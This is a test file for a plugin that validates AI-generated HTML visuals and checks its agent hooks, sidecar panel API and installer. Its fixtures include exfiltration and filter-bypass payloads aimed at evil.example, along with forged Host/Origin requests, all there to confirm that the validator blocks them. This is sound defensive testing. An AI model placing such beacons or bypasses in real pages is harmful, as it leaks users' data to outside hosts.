// Comprehensive tests for shared 12-rule validator, 6 skeletons, Antigravity hooks & Sidecar panel,
// Codex standalone plugin, and DeepSeek Harness standalone plugin. Runs in isolated temp dirs.
import assert from 'node:assert/strict'
import * as fs from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join, resolve } from 'node:path'
import { spawnSync } from 'node:child_process'
import { root, templateFiles } from './build.mjs'
import {
  findBrokenEmbeds,
  isVisualHtmlCandidate,
  validateVisualHtml
} from '../core/validator.mjs'
import { runPreInvocation } from '../hooks/pre-invocation.mjs'
import { runPostToolUse } from '../hooks/post-tool-use.mjs'
import { runStop } from '../hooks/stop.mjs'
import { pruneTurnStates, readHistory, readSettings, writeSettings, writeTurnState } from '../hooks/lib/common.mjs'
import { inspectAllHosts } from '../hooks/lib/hosts.mjs'
import {
  createStandaloneServer,
  dispatchApi,
  listenOnSafeLoopbackPort,
  shouldUseSidecarSdk,
  WHATWG_BAD_EPHEMERAL_PORTS
} from '../sidecars/panel/server.mjs'

const parent = resolve(tmpdir())
const work = fs.mkdtempSync(join(parent, 'nvu-hooks-'))

const validDoc = (extraHead = '', extraBody = '', extraScript = '') => `<!doctype html>
<!-- VISUAL_META {"id":"demo-1","title":"Demo","summary":"Sample visual","elements":[{"id":"a","visual":"blue bar","meaning":"metric"}],"initialState":{"v":1}} -->
<html lang="en"><head><meta charset="utf-8">${extraHead}</head>
<body style="margin:0;padding:0;background:transparent"><div><svg viewBox="0 0 200 100" height="100"><text x="10" y="20" font-size="12">OK</text></svg>${extraBody}</div>
<script>const x = 1; ${extraScript}</script></body></html>`

try {
  // 1. Validate all 6 bundled skeletons across all 4 host profiles (0 errors, 0 warnings).
  const tpls = templateFiles()
  assert.equal(tpls.length, 6, 'Expected 6 reusable component skeletons')
  const latencies = []
  for (const tpl of tpls) {
    const html = fs.readFileSync(join(root, 'core/templates', tpl), 'utf8')
    for (const host of ['antigravity', 'codex', 'dsh', 'offline']) {
      const res = validateVisualHtml(html, { host })
      latencies.push(res.stats.elapsedMs)
      assert.equal(res.errors.length, 0, tpl + ' failed on ' + host + ': ' + JSON.stringify(res.errors))
      assert.equal(res.warnings.length, 0, tpl + ' warned on ' + host + ': ' + JSON.stringify(res.warnings))
    }
  }

  // 2. 40+ golden fixture matrix covering E1..E7, W1..W5, and zero false positives on normal web HTML.
  const errorCases = [
    ['E1_META_MISSING', '<!doctype html><html><body>no meta</body></html>', {}],
    ['E1_META_MISSING', '<!doctype html>' + '\n'.repeat(28) + '<!-- VISUAL_META {"id":"a","title":"b","summary":"c","elements":[{"id":"1","visual":"v","meaning":"m"}],"initialState":{}} --><html></html>', {}],
    ['E2_META_SCHEMA', '<!doctype html>\n<!-- VISUAL_META {broken json} --><html></html>', {}],
    ['E2_META_SCHEMA', '<!doctype html>\n<!-- VISUAL_META {"id":"a","title":"b","summary":"c","elements":[{"name":"wrong","meaning":"m"}],"initialState":{}} --><html></html>', {}],
    ['E2_META_SCHEMA', '<!doctype html>\n<!-- VISUAL_META {"id":"a","title":"b","summary":"c","elements":[],"initialState":{}} --><html></html>', {}],
    ['E2_META_SCHEMA', '<!doctype html>\n<!-- VISUAL_META {"id":"a","title":"b","summary":"c","elements":[{"id":"1","visual":"v","meaning":"m"}],"initialState":[]} --><html></html>', {}],
    ['E3_JS_SYNTAX', validDoc('', '', 'const = ;'), {}],
    ['E3_JS_SYNTAX', validDoc('', '', 'function f( {'), {}],
    ['E4_FORBIDDEN_ASSET', validDoc('<script src="https://cdn.example.com/lib.js"></script>'), { host: 'antigravity' }],
    ['E4_FORBIDDEN_ASSET', validDoc('<script src="https://www.gstatic.com/antigravity/web/dev/tailwindcss.min.js"></script>'), { host: 'dsh' }],
    ['E4_FORBIDDEN_ASSET', validDoc('<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter">'), { host: 'antigravity' }],
    ['E4_FORBIDDEN_ASSET', validDoc('', '<img src="https://evil.example/a.png">'), { host: 'antigravity' }],
    ['E4_FORBIDDEN_ASSET', validDoc('', '', 'fetch("/api/secret")'), { host: 'antigravity' }],
    ['E4_FORBIDDEN_ASSET', validDoc('', '', 'window.parent.postMessage("x","*")'), { host: 'antigravity' }],
    ['E4_FORBIDDEN_ASSET', validDoc('', '<iframe></iframe>'), { host: 'dsh' }],
    ['E4_FORBIDDEN_ASSET', validDoc('', '<form action="/x"></form>'), { host: 'offline' }],
    ['E4_FORBIDDEN_ASSET', validDoc('<meta http-equiv="refresh" content="0">'), { host: 'dsh' }],
    ['E5_VIEWPORT_COLLAPSE', validDoc('', '<div class="h-screen">x</div>'), {}],
    ['E5_VIEWPORT_COLLAPSE', validDoc('', '<div class="min-h-screen">x</div>'), {}],
    ['E5_VIEWPORT_COLLAPSE', validDoc('<style>.box{height:100vh}</style>'), {}],
    ['E5_VIEWPORT_COLLAPSE', validDoc('<style>body{height:100%}</style>'), {}],
    ['E6_ROOT_TOKEN_OVERRIDE', validDoc('<style>:root{--foreground:#000}</style>'), { host: 'antigravity' }],
    ['E6_ROOT_TOKEN_OVERRIDE', validDoc('<style>.x{color:var(--vscode-editor-foreground)}</style>'), { host: 'antigravity' }]
  ]
  for (const [expectedCode, html, opts] of errorCases) {
    const res = validateVisualHtml(html, opts)
    latencies.push(res.stats.elapsedMs)
    assert.ok(res.errors.some(e => e.code === expectedCode), 'Expected ' + expectedCode + ' got ' + JSON.stringify(res.errors))
  }

  // Valid allowlisted gstatic Tailwind in Antigravity + fragment mode in Codex.
  const agValid = validateVisualHtml(
    validDoc('<script src="https://www.gstatic.com/antigravity/web/dev/tailwindcss.min.js"></script>'),
    { host: 'antigravity' }
  )
  assert.equal(agValid.ok, true, JSON.stringify(agValid.errors))

  const codexFrag = validateVisualHtml(
    '<!-- VISUAL_META {"id":"frag-1","title":"Frag","summary":"Codex fragment","elements":[{"id":"n1","visual":"box","meaning":"node"}],"initialState":{}} -->\n<div id="root"><svg viewBox="0 0 100 60" height="60"><text x="8" y="20" font-size="12">Hi</text></svg></div>',
    { host: 'codex', fragment: true }
  )
  assert.equal(codexFrag.ok, true, JSON.stringify(codexFrag.errors))

  // Warnings W1..W5.
  const warnCases = [
    ['W1_FONT_LT_12', validDoc('', '<svg><text font-size="10.5">tiny</text></svg>'), {}],
    ['W2_CONTRAST_WHITE_WARN', validDoc('', '<svg><text fill="#ffffff">P1000</text></svg>', 'function pktColor(){return "var(--warning)"}'), {}],
    ['W3_EMOJI_CONTROL', validDoc('', '<button>▶ Play</button>'), {}],
    ['W4_MOTION_LIFECYCLE', validDoc('', '', 'setInterval(() => {}, 1000)'), {}],
    ['W5_SIZE_BUDGET', validDoc('', '<svg class="h-[300px]"></svg><svg class="h-[260px]"></svg>'), { maxHeight: 450 }]
  ]
  for (const [expectedCode, html, opts] of warnCases) {
    const res = validateVisualHtml(html, opts)
    latencies.push(res.stats.elapsedMs)
    assert.ok(res.warnings.some(w => w.code === expectedCode), 'Expected warning ' + expectedCode + ' got ' + JSON.stringify(res.warnings))
  }

  // Zero false positives on normal web project HTML files AND on JS vars/strings inside visuals!
  const jsSafeVisual = validDoc(
    '',
    '<p>const action="retry" in text</p>',
    'const esc = s => String(s).replace(/[&<>"\']/g, ""); const src = "R1"; let action = "step"; const note = "无需调用 window.parent.postMessage 或 fetch()"; // window.top comment'
  )
  const jsSafeRes = validateVisualHtml(jsSafeVisual, { host: 'antigravity' })
  assert.equal(jsSafeRes.ok, true, 'JS vars/strings/regexes must not false-positive: ' + JSON.stringify(jsSafeRes.errors))
  const jsSafeDsh = validateVisualHtml(jsSafeVisual, { host: 'dsh' })
  assert.equal(jsSafeDsh.ok, true, 'dsh validator must not false-positive on JS vars: ' + JSON.stringify(jsSafeDsh.errors))

  // Real fetch() after regex /[&<>"']/g and inside template interpolation ${...} MUST still be caught!
  const regexThenFetch = validDoc('', '', 'const esc = s => String(s).replace(/[&<>"\']/g, ""); fetch("/secret");')
  assert.ok(validateVisualHtml(regexThenFetch, { host: 'antigravity' }).errors.some(e => e.code === 'E4_FORBIDDEN_ASSET'))
  const tplFetch = validDoc('', '', 'const msg = `hi ${fetch("/secret")}`;')
  assert.ok(validateVisualHtml(tplFetch, { host: 'antigravity' }).errors.some(e => e.code === 'E4_FORBIDDEN_ASSET'))

  // v1.3.3 regressions (P1-4, P2-1, P2-2, P2-3):
  // P1-4: `>` inside quoted attribute must NEVER truncate tag parsing and bypass src/href!
  for (const bypassHtml of [
    validDoc('', '<img alt=">" src="https://evil.example/x.png">'),
    validDoc('', '<a title=">" href="https://evil.example">click</a>'),
    validDoc('<script title=">" src="https://evil.example/x.js"></script>')
  ]) {
    assert.ok(validateVisualHtml(bypassHtml, { host: 'antigravity' }).errors.some(e => e.code === 'E4_FORBIDDEN_ASSET'),
      'P1-4 quoted > bypass must be caught: ' + bypassHtml)
  }

  // P2-1: srcset candidate URL, @import string, protocol-relative //, background/object data, meta refresh, dynamic fetch, location, onerror, new Image
  for (const ev of [
    validDoc('', '<img srcset="data:image/png;base64,AAAA 1x, https://evil.example/x.png 2x">'),
    validDoc('<style>@import "https://evil.example/a.css";</style>'),
    validDoc('<style>.a{background:url(//evil.example/x.png)}</style>'),
    validDoc('', '<div background="https://evil.example/x.png"></div>'),
    validDoc('', '<object data="https://evil.example/x"></object>'),
    validDoc('<meta http-equiv="refresh" content="0;url=https://evil.example">'),
    validDoc('', '', 'window["fetch"]("https://evil.example")'),
    validDoc('', '', 'location.href = "https://evil.example/?d=x"'),
    validDoc('', '<img src="data:image/png;base64,AAAA" onerror="fetch(\'https://evil.example\')">'),
    validDoc('', '', 'const im = new Image(); im.src = "https://evil.example/x.png"')
  ]) {
    assert.ok(validateVisualHtml(ev, { host: 'antigravity' }).errors.some(e => e.code === 'E4_FORBIDDEN_ASSET'),
      'P2-1 vector must be caught: ' + ev)
  }

  // P2-2: E5/E6 must NOT false-positive on JS strings, AND must catch multi-selector html/body and html token overrides!
  const jsCssStr = validDoc('', '', 'const css = "height:100vh"; const s = ":root{--foreground:red}";')
  assert.equal(validateVisualHtml(jsCssStr, { host: 'antigravity' }).ok, true, 'P2-2 JS strings must not trigger E5/E6')
  assert.ok(validateVisualHtml(validDoc('<style>html, body, .wrap { height: 100% }</style>'), { host: 'antigravity' })
    .errors.some(e => e.code === 'E5_VIEWPORT_COLLAPSE'), 'P2-2 multi-selector html,body,.wrap height:100% must fail E5')
  assert.ok(validateVisualHtml(validDoc('<style>html { --foreground: red }</style>'), { host: 'antigravity' })
    .errors.some(e => e.code === 'E6_ROOT_TOKEN_OVERRIDE'), 'P2-2 html token override must fail E6')

  // P2-3: script type json/ld+json/template/module must NOT fail E3; block-then-regex passes; postfix ++ division catches fetch!
  for (const validScriptType of [
    validDoc('', '<script type="application/json">{"a":1}</script>'),
    validDoc('', '<script type="application/ld+json">{"@type":"Thing"}</script>'),
    validDoc('', '<script type="text/template"><div>{{x}}</div></script>'),
    validDoc('', '<script type="module">await Promise.resolve(1)</script>'),
    validDoc('', '', 'if (true) {} /fetch()/.test("")')
  ]) {
    const r = validateVisualHtml(validScriptType, { host: 'antigravity' })
    assert.equal(r.ok, true, 'P2-3 valid script form failed: ' + JSON.stringify(r.errors))
  }
  assert.ok(
    validateVisualHtml(validDoc('', '', 'let x = 1; x++ / fetch("https://evil.example/x") / 2;'), { host: 'antigravity' })
      .errors.some(e => e.code === 'E4_FORBIDDEN_ASSET'),
    'P2-3 postfix ++ followed by / fetch(...) / 2 must be caught as E4'
  )

  for (const normalPath of ['D:/app/index.html', 'D:/app/public/login.html', '/repo/dist/index.html']) {
    assert.equal(isVisualHtmlCandidate(normalPath, '<!doctype html><html><body>App</body></html>', {
      artifactDirectoryPath: 'C:/brain/conv-1'
    }), false)
  }
  assert.equal(isVisualHtmlCandidate('C:/brain/conv-1/demo.html', '<html></html>', {
    artifactDirectoryPath: 'C:/brain/conv-1'
  }), true)
  assert.equal(isVisualHtmlCandidate('D:/proj/.native-visual-ui/previews/visual-a.html', '<html></html>', {}), true)

  // Performance budget: p95 < 150ms.
  latencies.sort((a, b) => a - b)
  const p95 = latencies[Math.floor(latencies.length * 0.95)]
  assert.ok(p95 < 150, 'Validator p95 latency exceeded 150ms: ' + p95 + 'ms')

  // E7_BROKEN_EMBED detection.
  const existingHtml = join(work, 'exists.html')
  fs.writeFileSync(existingHtml, validDoc())
  const okEmbedReply = `<agent-embed src="file:///${existingHtml.replaceAll('\\', '/')}"></agent-embed>`
  assert.equal(findBrokenEmbeds(okEmbedReply).length, 0)
  const badEmbedReply = `<agent-embed src="file:///${join(work, 'missing_visual.html').replaceAll('\\', '/')}"></agent-embed>`
  assert.equal(findBrokenEmbeds(badEmbedReply).length, 1)

  // 3. Antigravity Hook protojson strict contract tests.
  const stateDir = join(work, 'state')
  const hookEnv = { ...process.env, NVU_STATE_DIR: stateDir }
  const artDir = join(work, 'artifacts')
  fs.mkdirSync(artDir, { recursive: true })

  // PreInvocation default -> {} (strictly empty, zero steady-state overhead).
  const preDefault = runPreInvocation(JSON.stringify({ conversationId: 'c1', invocationNum: 0 }), hookEnv)
  assert.deepEqual(preDefault, {})

  // PreInvocation non-default -> strictly { injectSteps: [{ systemMessage: { systemMessage } }] }.
  writeSettings(stateDir, { mode: 'proactive', heightMode: '360' })
  const preActive = runPreInvocation(JSON.stringify({ conversationId: 'c1', invocationNum: 0 }), hookEnv)
  assert.deepEqual(Object.keys(preActive), ['injectSteps'])
  assert.equal(typeof preActive.injectSteps[0].systemMessage.systemMessage, 'string')
  assert.deepEqual(runPreInvocation(JSON.stringify({ conversationId: 'c1', invocationNum: 1 }), hookEnv), {})
  assert.deepEqual(runPreInvocation(JSON.stringify({ conversationId: 'c1', invocationNum: 0, isSubagent: true }), hookEnv), {})

  // PostToolUse ignores normal user HTML.
  const normalAppHtml = join(work, 'webapp/index.html')
  fs.mkdirSync(dirname(normalAppHtml), { recursive: true })
  fs.writeFileSync(normalAppHtml, '<!doctype html><html><body>Normal Web App</body></html>')
  assert.deepEqual(runPostToolUse(JSON.stringify({
    conversationId: 'c1',
    artifactDirectoryPath: artDir,
    toolCall: { name: 'write_file', args: { Path: normalAppHtml } }
  }), hookEnv), {})

  // PostToolUse catches broken visual HTML & returns strictly { overwriteResult }.
  const badArt = join(artDir, 'bad.html')
  fs.writeFileSync(badArt, '<!doctype html>\n<!-- VISUAL_META {"id":"x","title":"t","summary":"s","elements":[{"name":"bad","meaning":"m"}],"initialState":{}} --><html><body class="h-screen"><script>const = 1;</script></body></html>')
  const postBad = runPostToolUse(JSON.stringify({
    conversationId: 'c1',
    artifactDirectoryPath: artDir,
    toolCall: { name: 'write_file', args: { Path: badArt } }
  }), hookEnv)
  assert.deepEqual(Object.keys(postBad), ['overwriteResult'])
  assert.match(postBad.overwriteResult, /E2_META_SCHEMA/)
  assert.match(postBad.overwriteResult, /E3_JS_SYNTAX/)
  assert.match(postBad.overwriteResult, /E5_VIEWPORT_COLLAPSE/)

  // Fix badArt -> PostToolUse returns {} and records pass.
  fs.writeFileSync(badArt, validDoc())
  const postFixed = runPostToolUse(JSON.stringify({
    conversationId: 'c1',
    artifactDirectoryPath: artDir,
    toolCall: { name: 'write_file', args: { Path: badArt } }
  }), hookEnv)
  assert.deepEqual(postFixed, {})
  const hist = readHistory(stateDir)
  assert.equal(hist.stats.checked, 2)
  assert.equal(hist.stats.passed, 1)
  assert.equal(hist.stats.blocked, 1)

  // Stop hook catches dangling <agent-embed> (E7_BROKEN_EMBED) and strictly caps at 1 continuation.
  const stopBroken = runStop(JSON.stringify({
    conversationId: 'c2',
    terminationReason: 'NO_TOOL_CALL',
    continuationActive: false,
    lastAssistantReply: badEmbedReply
  }), hookEnv)
  assert.deepEqual(Object.keys(stopBroken).sort(), ['decision', 'reason'])
  assert.equal(stopBroken.decision, 'continue')
  assert.match(stopBroken.reason, /E7_BROKEN_EMBED/)
  // Second Stop in same turn must allow stop!
  assert.deepEqual(runStop(JSON.stringify({
    conversationId: 'c2',
    terminationReason: 'NO_TOOL_CALL',
    continuationActive: false,
    lastAssistantReply: badEmbedReply
  }), hookEnv), {})
  // continuationActive=true must always allow stop!
  assert.deepEqual(runStop(JSON.stringify({
    conversationId: 'c3',
    terminationReason: 'NO_TOOL_CALL',
    continuationActive: true,
    lastAssistantReply: badEmbedReply
  }), hookEnv), {})

  // Stop hook catches missing visual in proactive mode for ASCII diagram reply.
  const stopMissing = runStop(JSON.stringify({
    conversationId: 'c4',
    terminationReason: 'NO_TOOL_CALL',
    continuationActive: false,
    lastAssistantReply: '下面是实施方案与直观理解，说明架构改造前后的流向与对比细节：' + '详细说明'.repeat(40) + '\n```\nA --> B --> C\n  \\ / \n   \\/\n```'
  }), hookEnv)
  assert.equal(stopMissing.decision, 'continue')

  // Bootstrap CLI fail-open test.
  const bootRes = spawnSync(process.execPath, [join(root, 'hooks/bootstrap.mjs'), 'PreInvocation', 'pre-invocation.mjs'], {
    cwd: root, env: hookEnv, input: 'not json', encoding: 'utf8'
  })
  assert.equal(bootRes.status, 0)
  assert.equal(bootRes.stdout.trim(), '{}')

  // 4. Sidecar panel standalone HTTP API + CSRF verification.
  const { server, csrfToken } = createStandaloneServer({ stateDir, pluginRoot: root, env: hookEnv })
  await new Promise(r => server.listen(0, '127.0.0.1', r))
  const port = server.address().port
  try {
    const htmlRes = await fetch(`http://127.0.0.1:${port}/`)
    assert.equal(htmlRes.status, 200)
    assert.equal(htmlRes.headers.get('x-frame-options'), 'DENY')
    assert.match(htmlRes.headers.get('content-security-policy') || '', /frame-ancestors 'none'/)
    const panelHtml = await htmlRes.text()
    assert.ok(panelHtml.includes(csrfToken))
    // P1-1: panel HTML must prefer window.sidecar.fetch over bare global fetch and guard res.ok!
    assert.match(panelHtml, /window\.sidecar\.fetch/)
    assert.match(panelHtml, /!res\.ok/)

    // P2-11: DNS rebinding Host / Origin checks reject foreign Host/Origin with 403!
    const httpMod = await import('node:http')
    const rawHostReq = (path, headers) => new Promise((resFn, rejFn) => {
      const method = path === '/' ? 'GET' : 'POST'
      const r = httpMod.request({ host: '127.0.0.1', port, path, method, headers }, resp => {
        resp.resume()
        resp.on('end', () => resFn(resp.statusCode))
      })
      r.on('error', rejFn)
      if (method === 'POST') r.end('{}')
      else r.end()
    })
    assert.equal(await rawHostReq('/', { Host: 'evil.example' }), 403)
    assert.equal(await rawHostReq('/api/state', { Host: 'evil.example', 'X-NVU-CSRF': csrfToken }), 403)
    assert.equal(await rawHostReq('/api/state', { Host: `127.0.0.1:${port}`, Origin: 'http://evil.example', 'X-NVU-CSRF': csrfToken }), 403)

    // Missing CSRF -> 403
    const noCsrf = await fetch(`http://127.0.0.1:${port}/api/state`, { method: 'POST', body: '{}' })
    assert.equal(noCsrf.status, 403)

    // Valid CSRF -> 200 + live settings update + reset stats
    const stRes = await fetch(`http://127.0.0.1:${port}/api/state`, {
      method: 'POST', headers: { 'Content-Type': 'application/json', 'X-NVU-CSRF': csrfToken }, body: '{}'
    })
    const stJson = await stRes.json()
    assert.equal(stJson.ok, true)
    assert.equal(stJson.settings.mode, 'proactive')

    const updRes = await fetch(`http://127.0.0.1:${port}/api/settings`, {
      method: 'POST', headers: { 'Content-Type': 'application/json', 'X-NVU-CSRF': csrfToken },
      body: JSON.stringify({ mode: 'smart', strictGuard: true })
    })
    const updJson = await updRes.json()
    assert.equal(updJson.settings.mode, 'smart')
    assert.equal(updJson.settings.strictGuard, true)
    assert.equal(readSettings(stateDir).strictGuard, true)

    const rstRes = await fetch(`http://127.0.0.1:${port}/api/reset-stats`, {
      method: 'POST', headers: { 'Content-Type': 'application/json', 'X-NVU-CSRF': csrfToken }, body: '{}'
    })
    const rstJson = await rstRes.json()
    assert.equal(rstJson.history.stats.checked, 0)
  } finally {
    await new Promise(r => server.close(r))
  }

  // 5. Verify v1.3.3 Sidecar built-in 6-state parity (P1-2, P1-3, P2-12), SDK guard, safe port, and turn pruning.
  {
    const fakeHome = join(work, 'fake-home')
    const isoEnv = {
      ...process.env,
      USERPROFILE: fakeHome,
      HOME: fakeHome,
      CODEX_HOME: join(fakeHome, '.codex'),
      DSH_HOME: join(fakeHome, '.dsh')
    }
    fs.mkdirSync(join(fakeHome, '.gemini/config/plugins'), { recursive: true })
    fs.mkdirSync(isoEnv.CODEX_HOME, { recursive: true })
    const dshProfDir = join(isoEnv.DSH_HOME, 'profiles/desktop')
    fs.mkdirSync(dshProfDir, { recursive: true })
    fs.writeFileSync(join(dshProfDir, 'package.json'), JSON.stringify({
      dsh: { profile: { bundles: ['@deepseek-ai/dsh-base', '@deepseek-ai/dsh-web-app'] } }
    }))

    // Install all 3 real hosts using scripts/install.mjs into isolated fakeHome!
    const inst = spawnSync(process.execPath, [join(root, 'scripts/install.mjs'), '--target', 'all'], { env: isoEnv, encoding: 'utf8' })
    assert.equal(inst.status, 0, inst.stderr)

    // P1-2: builtin inspectAllHosts MUST match install.mjs (DSH = enabled, profile = desktop; Antigravity = enabled; Codex = enabled)!
    const agDir = join(fakeHome, '.gemini/config/plugins/native-visual-ui')
    const inspected = inspectAllHosts(isoEnv)
    assert.equal(inspected.find(h => h.host === 'antigravity')?.state, 'enabled')
    assert.equal(inspected.find(h => h.host === 'codex')?.state, 'enabled')
    assert.equal(inspected.find(h => h.host === 'dsh')?.state, 'enabled', 'P1-2 DSH must be enabled, not rules_only')
    assert.equal(inspected.find(h => h.host === 'dsh')?.profile, 'desktop')

    // Installed plugin dir without scripts/install.mjs still returns real builtin host states!
    const apiOut = dispatchApi('/api/state', {}, { stateDir, pluginRoot: agDir, env: isoEnv })
    assert.equal(apiOut.status, 200)
    assert.equal(apiOut.body.hosts.available, true)
    assert.equal(apiOut.body.hosts.source, 'builtin')
    assert.equal(apiOut.body.hosts.canRunActions, false)
    assert.equal(apiOut.body.hosts.hosts.find(h => h.host === 'dsh')?.state, 'enabled')

    // P1-3: Antigravity --disable MUST report state === 'disabled' (not needs_repair!), AND hooks.json mismatch MUST report needs_repair!
    const disAg = spawnSync(process.execPath, [join(root, 'scripts/install.mjs'), '--target', 'antigravity', '--disable'], { env: isoEnv, encoding: 'utf8' })
    assert.equal(disAg.status, 0, disAg.stderr)
    assert.equal(inspectAllHosts(isoEnv).find(h => h.host === 'antigravity')?.state, 'disabled', 'P1-3 disabled Antigravity must report disabled')

    const enAg = spawnSync(process.execPath, [join(root, 'scripts/install.mjs'), '--target', 'antigravity', '--enable'], { env: isoEnv, encoding: 'utf8' })
    assert.equal(enAg.status, 0, enAg.stderr)
    const hooksFile = join(agDir, 'hooks.json')
    const hooksOrig = fs.readFileSync(hooksFile, 'utf8')
    const hooksObj = JSON.parse(hooksOrig)
    hooksObj['native-visual-ui-guard'].enabled = false
    fs.writeFileSync(hooksFile, JSON.stringify(hooksObj, null, 2))
    const mismatchAg = inspectAllHosts(isoEnv).find(h => h.host === 'antigravity')
    assert.equal(mismatchAg?.state, 'needs_repair', 'P1-3 hooks.json enabled mismatch must report needs_repair')
    assert.ok(mismatchAg.reasons.some(r => r.code === 'hooks_state_mismatch'))
    fs.writeFileSync(hooksFile, hooksOrig)

    // P2-12: Indented markers -> needs_repair with canRepair: false; empty block -> needs_repair; disabled Codex with stale active SKILL.md -> needs_repair!
    const cxAgents = join(isoEnv.CODEX_HOME, 'AGENTS.md')
    const cxOrig = fs.readFileSync(cxAgents, 'utf8')
    fs.writeFileSync(cxAgents, '  <!-- native-visual-ui:begin -->\nhi\n<!-- native-visual-ui:end -->\n')
    const cxIndented = inspectAllHosts(isoEnv).find(h => h.host === 'codex')
    assert.equal(cxIndented?.state, 'needs_repair')
    assert.equal(cxIndented?.canRepair, false, 'P2-12 damaged markers must set canRepair: false')
    fs.writeFileSync(cxAgents, '<!-- native-visual-ui:begin -->\n\n<!-- native-visual-ui:end -->\n')
    assert.equal(inspectAllHosts(isoEnv).find(h => h.host === 'codex')?.state, 'needs_repair', 'P2-12 empty marker block must report needs_repair')
    fs.writeFileSync(cxAgents, cxOrig)

    const disCx = spawnSync(process.execPath, [join(root, 'scripts/install.mjs'), '--target', 'codex', '--disable'], { env: isoEnv, encoding: 'utf8' })
    assert.equal(disCx.status, 0, disCx.stderr)
    assert.equal(inspectAllHosts(isoEnv).find(h => h.host === 'codex')?.state, 'disabled')
    const cxActiveSkill = join(isoEnv.CODEX_HOME, 'skills/native-visual-ui/SKILL.md')
    fs.writeFileSync(cxActiveSkill, '# stale active skill')
    const cxStale = inspectAllHosts(isoEnv).find(h => h.host === 'codex')
    assert.equal(cxStale?.state, 'needs_repair', 'P2-12 disabled Codex with stale active SKILL.md must report needs_repair')
    assert.ok(cxStale.reasons.some(r => r.code === 'stale_active_skill'))
    fs.unlinkSync(cxActiveSkill)

    // shouldUseSidecarSdk guard & safe loopback port check.
    assert.equal(shouldUseSidecarSdk({}, true), false)
    assert.equal(shouldUseSidecarSdk({
      ANTIGRAVITY_LS_ADDRESS: '127.0.0.1:9999',
      ANTIGRAVITY_CSRF_TOKEN: 'tok',
      ANTIGRAVITY_SIDECAR_WEB_PORT: '8888',
      ANTIGRAVITY_SIDECAR_UI_TOKEN: 'ui'
    }, true), true)
    assert.equal(shouldUseSidecarSdk({
      ANTIGRAVITY_LS_ADDRESS: '127.0.0.1:9999',
      ANTIGRAVITY_CSRF_TOKEN: 'tok',
      ANTIGRAVITY_SIDECAR_WEB_PORT: '8888',
      ANTIGRAVITY_SIDECAR_UI_TOKEN: 'ui',
      NVU_PANEL_STANDALONE: '1'
    }, true), false)
    assert.equal(WHATWG_BAD_EPHEMERAL_PORTS.has(6000), true)

    const { server: s2 } = createStandaloneServer({ stateDir, pluginRoot: agDir, env: isoEnv })
    const safePort = await listenOnSafeLoopbackPort(s2, 0)
    assert.ok(safePort > 0 && !WHATWG_BAD_EPHEMERAL_PORTS.has(safePort))
    await new Promise(r => s2.close(r))

    // Turn state pruning when > maxFiles.
    const pruneStateDir = join(work, 'prune-state')
    for (let i = 0; i < 65; i++) {
      writeTurnState(pruneStateDir, 'conv-' + i, { htmlWritten: 0, writtenFiles: [], unfixedErrors: {}, stopContinued: false })
    }
    const left = fs.readdirSync(join(pruneStateDir, 'turns')).filter(f => f.endsWith('.json'))
    assert.ok(left.length <= 55, 'Expected turn files to be pruned below cap, got ' + left.length)
    assert.equal(pruneTurnStates(pruneStateDir, { maxFiles: 10, keepCount: 5 }) > 0, true)
  }

  // 6. Verify all 3 standalone drop-in plugin packages under source/plugins/.
  const agPkg = join(root, 'plugins/antigravity-native-visual-ui')
  assert.ok(fs.existsSync(join(agPkg, 'plugin.json')))
  assert.ok(fs.existsSync(join(agPkg, 'hooks.json')))
  assert.ok(fs.existsSync(join(agPkg, 'sidecars/panel/sidecar.json')))
  assert.ok(fs.existsSync(join(agPkg, 'hooks/lib/hosts.mjs')))
  assert.ok(fs.existsSync(join(agPkg, 'hooks/lib/validator.mjs')))

  const cxPkg = join(root, 'plugins/codex-native-visual-ui')
  const cxManifest = JSON.parse(fs.readFileSync(join(cxPkg, '.codex-plugin/plugin.json'), 'utf8'))
  assert.equal(cxManifest.name, 'native-visual-ui')
  const cxDetect = spawnSync(process.execPath, [join(cxPkg, 'scripts/check-visual.mjs'), '--detect'], {
    env: { ...process.env, CODEX_HOME: join(work, 'cx-fallback') }, encoding: 'utf8'
  })
  assert.equal(cxDetect.status, 0)
  assert.equal(JSON.parse(cxDetect.stdout).recommendedMode, 'codex_home_merge')

  const fragFile = join(work, 'codex-frag.html')
  fs.writeFileSync(fragFile, '<!-- VISUAL_META {"id":"cx-1","title":"T","summary":"S","elements":[{"id":"a","visual":"v","meaning":"m"}],"initialState":{}} -->\n<div><svg viewBox="0 0 100 60" height="60"><text x="5" y="20" font-size="12">OK</text></svg></div>')
  const cxCheckOk = spawnSync(process.execPath, [join(cxPkg, 'scripts/check-visual.mjs'), fragFile, '--fragment'], { encoding: 'utf8' })
  assert.equal(cxCheckOk.status, 0, cxCheckOk.stderr)

  const dshPkg = join(root, 'plugins/dsh-native-visual-ui')
  const dshManifest = JSON.parse(fs.readFileSync(join(dshPkg, 'package.json'), 'utf8'))
  assert.equal(dshManifest.name, 'dsh-native-visual-ui')
  assert.ok(fs.existsSync(join(dshPkg, 'cordis.patch.yml')))
  assert.ok(fs.existsSync(join(dshPkg, 'index.js')))
  assert.ok(fs.existsSync(join(dshPkg, 'client.js')))
  const dshAgents = fs.readFileSync(join(dshPkg, 'AGENTS.md'), 'utf8')
  assert.match(dshAgents, /Fast-path delivery/i, 'dsh AGENTS.md must enforce Fast-path delivery')
  assert.doesNotMatch(dshAgents, /verify operation via file:\/\//i, 'dsh AGENTS.md must not instruct shell/browser file:// verification')
  assert.doesNotMatch(dshAgents, /posts \{ type: 'nvu:resize'/i, 'dsh AGENTS.md must not tell pages to post manual nvu:resize')

  console.log('PASS validator (p95=' + p95 + 'ms, 40+ fixtures, 6 skeletons), Antigravity hooks protojson contracts, Sidecar API, and 3 standalone plugins')
} finally {
  if (dirname(work) === parent && work.startsWith(join(parent, 'nvu-hooks-'))) {
    fs.rmSync(work, { recursive: true, force: true })
  }
}
